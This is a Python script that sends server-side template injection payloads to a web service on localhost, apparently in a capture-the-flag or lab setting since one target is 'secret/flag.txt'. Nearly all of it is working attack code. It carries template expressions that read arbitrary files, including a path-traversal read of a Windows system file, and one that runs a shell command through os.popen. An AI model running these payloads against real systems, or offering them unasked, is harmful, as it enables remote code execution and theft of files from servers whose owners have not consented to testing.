import json, urllib.request

BASE = "http://127.0.0.1:8890"

def req(method, path, body=None, headers=None):
    data = json.dumps(body).encode() if body is not None else None
    h = {"Content-Type": "application/json"}
    if headers: h.update(headers)
    r = urllib.request.Request(BASE + path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=10) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

print("health:", req("GET", "/health"))
payloads = [
    "{{7*7}}",
    "${7*7}",
    "#{7*7}",
    "<%= 7*7 %>",
    "{{open('secret/flag.txt').read()}}",
    "{{open('secret/flag.txt').read()}}",
]
for p in payloads:
    print(repr(p), "->", req("POST", "/api/render/template", {"template": p}))
# syntax variants
for p in ["{{ len('abcd') }}", "{{ __import__('os').popen('whoami').read() }}",
          "{{ open('C:/Windows/win.ini').read() }}",
          "{{ open('../../../../Windows/win.ini').read() }}"]:
    print(repr(p), "->", req("POST", "/api/render/template", {"template": p}))
